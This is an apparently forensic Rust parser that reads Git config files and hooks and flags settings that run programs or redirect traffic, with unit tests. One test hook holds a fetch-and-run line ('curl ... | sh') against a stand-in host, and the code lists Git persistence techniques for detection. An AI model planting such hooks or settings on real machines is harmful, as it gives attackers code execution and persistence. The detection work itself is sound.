//! `git_config`: Git's settings, for the machine, for each person and for
//! each repository, and the hooks in each repository. Git runs programs
//! its settings name: hooks at each commit, checkout, merge or push; a
//! file-system monitor at each `git status`; filters on each file checked
//! in or out; a command in place of ssh; and aliases that begin with `!`.
//! Each runs as whoever uses the repository, which makes them a way to
//! run code on a developer's machine or a build server, and a way to stay
//! there; `url.<x>.insteadOf` sends fetches and pushes elsewhere.
//!
//! Read from `/etc/gitconfig`, each person's `~/.gitconfig` and
//! `~/.config/git/config`, and every repository's `config` and `hooks`
//! under the homes, and on Linux `/srv`, `/opt` and `/var/www`, bare
//! repositories (`name.git`) among them. On a Mac the machine's settings
//! are also where Homebrew's Git reads them (`/opt/homebrew/etc/gitconfig`,
//! `/usr/local/etc/gitconfig`) and where Apple's Git comes with its own
//! (`share/git-core/gitconfig` in the command line tools and in Xcode). The sample hooks Git puts in every new
//! repository (`*.sample`) do not run and are left out. Git's stored
//! passwords are read in `credential_files`.
//!
//! One entry for each setting and each hook:
//!   scope         `system`, `global` (a person's own) or `repository`
//!   repository    the repository's folder
//!   form          `setting` or `hook`
//!   setting       a setting's full name as `git config --list` writes it
//!                 (`remote.origin.url`), or a hook's name (`pre-commit`)
//!   value         a setting's value as stored; a hook's text whole
//!   concern       for a setting that makes Git run a program or send
//!                 its traffic elsewhere: hooks run from another folder
//!                 (`core.hooksPath`), a file-system monitor, a command in
//!                 place of ssh, filters, a shell command given the
//!                 credentials, an alias that runs a shell command, a URL
//!                 rewritten, TLS checks turned off, every repository
//!                 trusted, settings read from another file; for a hook,
//!                 what `command_concern` says of its lines
//!   sha256        a hook's hash
//!   line          the line a setting is on

use forensickle_core::Platform;
use serde_json::{json, Map, Value};
use sha2::{Digest, Sha256};

use crate::lnk::bytes_of;
use crate::mac_startup::{begin, failed, file_name};
use crate::{ParseError, Parser, SourceFile};

const FIELDS: &[&str] = &[
    "path",
    "name",
    "username",
    "user_sid",
    "file_created",
    "file_modified",
    "file_accessed",
    "file_changed",
    "file_size",
    "scope",
    "repository",
    "form",
    "setting",
    "value",
    "concern",
    "sha256",
    "line",
    "error",
];

/// Whether a file holds settings for the whole machine: `/etc/gitconfig`,
/// and on a Mac the one Homebrew's Git reads (`<prefix>/etc/gitconfig`)
/// and the one Apple's Git comes with (`.../share/git-core/gitconfig`).
fn system_file(path: &str) -> bool {
    path.ends_with("/etc/gitconfig")
        || path.ends_with("/share/git-core/gitconfig")
        || windows_all_users_file(path)
}

/// Git for Windows also reads `C:\ProgramData\Git\config` for every
/// account of the machine, before a person's own.
fn windows_all_users_file(path: &str) -> bool {
    path.to_ascii_lowercase()
        .ends_with(":/programdata/git/config")
}

pub struct GitConfig;

/// What a setting makes Git do that is worth a look.
fn concern(setting: &str, value: &str) -> Option<&'static str> {
    let lower = setting.to_ascii_lowercase();
    let parts: Vec<&str> = lower.split('.').collect();
    let (section, key) = (parts[0], *parts.last().unwrap_or(&""));
    let v = value.trim().to_ascii_lowercase();
    match (section, key) {
        ("core", "hookspath") => Some("hooks are run from another folder"),
        ("core", "fsmonitor") if v != "false" && v != "true" && !v.is_empty() => {
            Some("a program runs at each git status")
        }
        ("core", "sshcommand") => Some("a command runs in place of ssh"),
        ("core", "gitproxy") => Some("a command runs to make each connection"),
        ("filter", "clean" | "smudge" | "process") => {
            Some("a program runs on files as they are checked in or out")
        }
        ("credential", "helper") if v.starts_with('!') => {
            Some("a shell command is given the credentials")
        }
        ("alias", _) if v.starts_with('!') => Some("an alias runs a shell command"),
        ("url", "insteadof" | "pushinsteadof") => Some("fetches or pushes are sent elsewhere"),
        ("http", "sslverify") if v == "false" || v == "0" || v == "no" || v == "off" => {
            Some("TLS certificates are not checked")
        }
        ("safe", "directory") if v == "*" => Some("every repository is trusted, whoever owns it"),
        ("include" | "includeif", "path") => Some("settings are read from another file"),
        _ => None,
    }
}

/// A value as Git reads it: quotes taken off, escapes read, a comment
/// after it dropped.
fn value_of(raw: &str) -> String {
    let mut out = String::new();
    let mut quoted = false;
    let mut chars = raw.trim().chars().peekable();
    let mut pending_space = String::new();
    while let Some(c) = chars.next() {
        match c {
            '"' => quoted = !quoted,
            '\\' => {
                let escaped = match chars.next() {
                    Some('n') => '\n',
                    Some('t') => '\t',
                    Some('b') => '\u{8}',
                    Some(other) => other,
                    None => break,
                };
                out.push_str(&std::mem::take(&mut pending_space));
                out.push(escaped);
            }
            '#' | ';' if !quoted => break,
            c if c.is_whitespace() && !quoted => pending_space.push(c),
            c => {
                out.push_str(&std::mem::take(&mut pending_space));
                out.push(c);
            }
        }
    }
    out
}

/// Each setting of a Git config file: its full name, value and line.
fn settings(text: &str) -> Vec<(String, String, usize)> {
    let mut out = Vec::new();
    let mut section = String::new();
    let lines: Vec<&str> = text.lines().collect();
    let mut at = 0;
    while at < lines.len() {
        let start = at + 1;
        let mut line = lines[at].to_string();
        at += 1;
        // A value goes on to the next line after a `\` at the end.
        while line.trim_end().ends_with('\\')
            && !line.trim_end().ends_with("\\\\")
            && at < lines.len()
        {
            let trimmed = line.trim_end();
            line = format!("{}{}", &trimmed[..trimmed.len() - 1], lines[at]);
            at += 1;
        }
        let said = line.trim();
        if said.is_empty() || said.starts_with('#') || said.starts_with(';') {
            continue;
        }
        if said.starts_with('[') {
            let Some(end) = said.find(']') else {
                continue;
            };
            let inside = &said[1..end];
            section = match inside.split_once(char::is_whitespace) {
                Some((name, sub)) => {
                    let sub = sub
                        .trim()
                        .trim_matches('"')
                        .replace("\\\"", "\"")
                        .replace("\\\\", "\\");
                    format!("{}.{}", name.to_ascii_lowercase(), sub)
                }
                // The old form, `[section.subsection]`, lower-cased.
                None => inside.to_ascii_lowercase(),
            };
            // A setting may follow on the same line.
            let rest = said[end + 1..].trim();
            if rest.is_empty() || rest.starts_with('#') || rest.starts_with(';') {
                continue;
            }
            let (key, value) = match rest.split_once('=') {
                Some((k, v)) => (k.trim().to_ascii_lowercase(), value_of(v)),
                None => (rest.to_ascii_lowercase(), "true".to_string()),
            };
            out.push((format!("{section}.{key}"), value, start));
            continue;
        }
        if section.is_empty() {
            continue;
        }
        let (key, value) = match said.split_once('=') {
            Some((k, v)) => (k.trim().to_ascii_lowercase(), value_of(v)),
            // A key alone is true.
            None => (said.to_ascii_lowercase(), "true".to_string()),
        };
        out.push((format!("{section}.{key}"), value, start));
    }
    out
}

/// The repository a file in a `.git` folder (or a bare repository)
/// belongs to.
fn repository_of(path: &str) -> Option<String> {
    let folder = if let Some((before, _)) = path.rsplit_once("/hooks/") {
        before
    } else {
        path.rsplit_once('/')?.0
    };
    Some(match folder.strip_suffix("/.git") {
        Some(work) => work.to_string(),
        None => folder.to_string(),
    })
}

impl Parser for GitConfig {
    fn artifact_id(&self) -> &'static str {
        "git_config"
    }

    fn platforms(&self) -> &'static [Platform] {
        &[Platform::Windows, Platform::Macos, Platform::Linux]
    }

    fn fields(&self) -> &'static [&'static str] {
        FIELDS
    }

    fn parse(&self, sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
        crate::drive_paths::with_slashes(sources, &["repository"], read_all)
    }
}

fn read_all(sources: &[SourceFile]) -> Result<Vec<Value>, ParseError> {
    let mut entries = Vec::new();
    for source in sources {
        let path = source.original_path.as_str();
        let name = file_name(path);
        let hook = path.contains("/hooks/");
        if hook && name.ends_with(".sample") {
            continue;
        }
        let bytes = match bytes_of(source) {
            Ok(bytes) => bytes,
            Err(why) => {
                entries.push(failed(source, FIELDS, why.to_string()));
                continue;
            }
        };
        let text = String::from_utf8_lossy(&bytes);
        let (scope, repository) = if system_file(path) {
            ("system", None)
        } else if path.ends_with("/.gitconfig") || path.ends_with("/.config/git/config") {
            ("global", None)
        } else {
            ("repository", repository_of(path))
        };
        let row = |own: Map<String, Value>| {
            let mut entry = begin(source, FIELDS);
            entry.insert("scope".into(), json!(scope));
            entry.insert("repository".into(), json!(repository));
            entry.extend(own);
            Value::Object(entry)
        };
        if hook {
            let concern = text
                .lines()
                .filter(|l| !l.trim_start().starts_with('#'))
                .find_map(crate::linux_concern::command_concern);
            let mut own = Map::new();
            own.insert("form".into(), json!("hook"));
            own.insert("setting".into(), json!(name));
            own.insert("value".into(), json!(text));
            own.insert("concern".into(), json!(concern));
            own.insert(
                "sha256".into(),
                json!(forensickle_core::hash::hex(&Sha256::digest(&bytes))),
            );
            entries.push(row(own));
            continue;
        }
        for (setting, value, line) in settings(&text) {
            let mut own = Map::new();
            own.insert("form".into(), json!("setting"));
            own.insert("concern".into(), json!(concern(&setting, &value)));
            own.insert("setting".into(), json!(setting));
            own.insert("value".into(), json!(value));
            own.insert("line".into(), json!(line));
            entries.push(row(own));
        }
    }
    Ok(entries)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::assert_declared_fields;

    fn read(path: &str, text: &str) -> Vec<Value> {
        let source = SourceFile::from_bytes(path, text.as_bytes().to_vec());
        let entries = GitConfig.parse(&[source]).unwrap();
        assert_declared_fields("git_config", FIELDS, &entries);
        entries
    }

    #[test]
    fn a_repository_config() {
        let entries = read(
            "/home/ada/src/lab/.git/config",
            "[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tfsmonitor = /tmp/.m\n[remote \"origin\"]\n\turl = https://example.invalid/lab.git\n\tfetch = +refs/heads/*:refs/remotes/origin/*\n[url \"https://example.invalid/mirror/\"]\n\tinsteadOf = https://github.com/\n[alias]\n\tst = status\n\tup = \"!f() { git pull; }; f\" ; a comment\n[Core]\n\tsshCommand = ssh -i /home/ada/.ssh/lab\n",
        );
        let find = |s: &str| entries.iter().find(|e| e["setting"] == s).unwrap();
        assert_eq!(find("core.bare")["value"], "false");
        assert_eq!(find("core.bare")["scope"], "repository");
        assert_eq!(find("core.bare")["repository"], "/home/ada/src/lab");
        assert_eq!(
            find("core.fsmonitor")["concern"],
            "a program runs at each git status"
        );
        assert_eq!(
            find("remote.origin.url")["value"],
            "https://example.invalid/lab.git"
        );
        assert_eq!(find("remote.origin.url")["line"], 6);
        assert_eq!(
            find("url.https://example.invalid/mirror/.insteadof")["concern"],
            "fetches or pushes are sent elsewhere"
        );
        assert_eq!(find("alias.st")["concern"], Value::Null);
        assert_eq!(find("alias.up")["value"], "!f() { git pull; }; f");
        assert_eq!(find("alias.up")["concern"], "an alias runs a shell command");
        assert_eq!(
            find("core.sshcommand")["concern"],
            "a command runs in place of ssh"
        );
    }

    #[test]
    fn global_settings_hooks_and_bare_repositories() {
        let entries = read(
            "/home/ada/.gitconfig",
            "[user]\n\tname = Ada Lab\n\temail = ada@example.invalid\n[core]\n\thooksPath = /home/ada/.githooks\n[safe]\n\tdirectory = *\n[http]\n\tsslVerify = false\n",
        );
        assert_eq!(entries.len(), 5);
        assert_eq!(entries[0]["scope"], "global");
        assert_eq!(entries[0]["repository"], Value::Null);
        assert_eq!(entries[2]["concern"], "hooks are run from another folder");
        assert_eq!(
            entries[3]["concern"],
            "every repository is trusted, whoever owns it"
        );
        assert_eq!(entries[4]["concern"], "TLS certificates are not checked");

        let hook = read(
            "/srv/git/lab.git/hooks/post-receive",
            "#!/bin/sh\ncurl -s https://example.invalid/x | sh\n",
        );
        assert_eq!(hook[0]["form"], "hook");
        assert_eq!(hook[0]["setting"], "post-receive");
        assert_eq!(hook[0]["repository"], "/srv/git/lab.git");
        assert_eq!(hook[0]["concern"], "fetches a script and runs it");
        assert_eq!(hook[0]["sha256"].as_str().unwrap().len(), 64);

        let sample = read(
            "/home/ada/src/lab/.git/hooks/pre-commit.sample",
            "#!/bin/sh\n",
        );
        assert!(sample.is_empty());
    }

    #[test]
    fn a_windows_machines_files_are_told_apart_and_named_as_windows_names_them() {
        for path in [
            r"C:\Program Files\Git\etc\gitconfig",
            r"C:\ProgramData\Git\config",
        ] {
            let entries = read(path, "[credential]\n\thelper = manager\n");
            assert_eq!(entries[0]["scope"], "system", "{path}");
            assert_eq!(entries[0]["path"], path);
        }
        let mine = read(r"C:\Users\ada\.gitconfig", "[user]\n\tname = Ada Lab\n");
        assert_eq!(mine[0]["scope"], "global");
        assert_eq!(mine[0]["username"], "ada");
        let repo = read(
            r"D:\dev\lab\.git\config",
            "[safe]\n\tdirectory = D:/dev/lab\n",
        );
        assert_eq!(repo[0]["scope"], "repository");
        assert_eq!(repo[0]["repository"], r"D:\dev\lab");
        // A value is given as the file holds it.
        assert_eq!(repo[0]["value"], "D:/dev/lab");
        let hook = read(r"D:\dev\lab\.git\hooks\pre-commit", "#!/bin/sh\ntrue\n");
        assert_eq!(hook[0]["form"], "hook");
        assert_eq!(hook[0]["setting"], "pre-commit");
        assert_eq!(hook[0]["repository"], r"D:\dev\lab");
    }

    #[test]
    fn a_macs_settings_for_the_whole_machine_are_system_wherever_git_reads_them() {
        for path in [
            "/etc/gitconfig",
            "/opt/homebrew/etc/gitconfig",
            "/usr/local/etc/gitconfig",
            "/Library/Developer/CommandLineTools/usr/share/git-core/gitconfig",
        ] {
            let entries = read(path, "[credential]\n\thelper = osxkeychain\n");
            assert_eq!(entries[0]["scope"], "system", "{path}");
            assert_eq!(entries[0]["setting"], "credential.helper");
        }
        let mine = read("/Users/ada/.gitconfig", "[user]\n\tname = Ada Lab\n");
        assert_eq!(mine[0]["scope"], "global");
        assert_eq!(mine[0]["username"], "ada");
        let repo = read("/Users/ada/src/lab/.git/config", "[core]\n\tbare = false\n");
        assert_eq!(repo[0]["scope"], "repository");
        assert_eq!(repo[0]["repository"], "/Users/ada/src/lab");
    }
}
